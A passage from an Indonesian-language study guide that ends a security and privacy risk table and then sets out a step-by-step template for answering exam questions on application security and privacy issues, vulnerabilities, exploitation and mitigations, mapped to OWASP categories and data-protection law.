| Privacy | Data sensitif terekam di log | Log mencatat body request lengkap termasuk password atau NIK | Orang dalam atau penyerang yang membaca log mendapat data pribadi | Jangan mencatat data pribadi, masking, batasi akses log |
| Privacy | Nilai mahasiswa terlihat oleh mahasiswa lain | Halaman rekap menampilkan nama dan nilai seluruh kelas | Mahasiswa melihat nilai teman tanpa izin | Tampilkan hanya nilai milik sendiri, data agregat untuk kelas |

Tabel tersebut sengaja menyandingkan setiap issue dengan satu vulnerability, satu eksploitasi, dan satu solusi, sehingga jawaban tetap konsisten bila soal memecah keempatnya ke bagian yang berbeda.

### Langkah pengerjaan

Templat ini menjawab soal "2 issue security dan 2 issue privacy, 2 vulnerability security dan 2 vulnerability privacy, eksploitasi, solusi" untuk aplikasi studi kasus apa pun.

Input soal: deskripsi aplikasi, jumlah pengguna, dan pembagian subsoal.

1. **Identifikasi konteks** dalam dua kalimat: aset bernilai, aktor, dan titik masuk. Sebut jumlah pengguna bila relevan, misalnya 1000 pengguna membuat dampak kebocoran besar dan menjadikan availability penting saat jam sibuk.
2. **Issue security (dua butir)**: pilih dua dari pengambilalihan akun, pengubahan nilai atau data, pencurian sesi, kebocoran database, dan gangguan ketersediaan. Tulis sebagai dampak bisnis dan sebut sifat CIA-nya.
3. **Issue privacy (dua butir)**: pilih dua dari data pribadi terbuka ke pengguna lain, pelacakan tanpa persetujuan, retensi berlebih, dan data pribadi di log. Sebut prinsip perlindungan data yang dilanggar.
4. **Vulnerability (dua per jenis)**: untuk setiap issue, tulis kelemahan teknis penyebabnya dan kode OWASP-nya bila ada (A01 IDOR, A05 XSS atau SQL injection, A07 login lemah, A02 CORS longgar). Untuk privacy, tulis kelemahan desain data (field berlebih, tanpa consent, tanpa retensi, logging berlebih).
5. **Eksploitasi**: untuk setiap vulnerability, tulis langkah penyerang secara konkret, termasuk input atau request yang dikirim, dan hasil yang didapat.
6. **Solusi**: untuk setiap vulnerability, tulis control utama dan satu control pendukung, lalu sebut cara kerjanya. Ambil dari daftar hardening agar setiap solusi terpetakan ke risiko OWASP atau UU PDP.
7. **Periksa kelengkapan**: jumlah butir per jenis sesuai permintaan, setiap vulnerability punya eksploitasi dan solusi, dan butir privacy tidak berisi serangan pihak luar saja.

Bentuk jawaban akhir: satu blok per subsoal; untuk subsoal gabungan, satu tabel dengan kolom issue, vulnerability, eksploitasi, solusi, dan baris terpisah untuk security dan privacy.

Bila aplikasi studi kasus juga menuntut pembahasan performa atau penerapan di produksi, gunakan materi [Performance Engineering](performa.md) dan [From Classroom to Production](produksi.md) sebagai pelengkap.
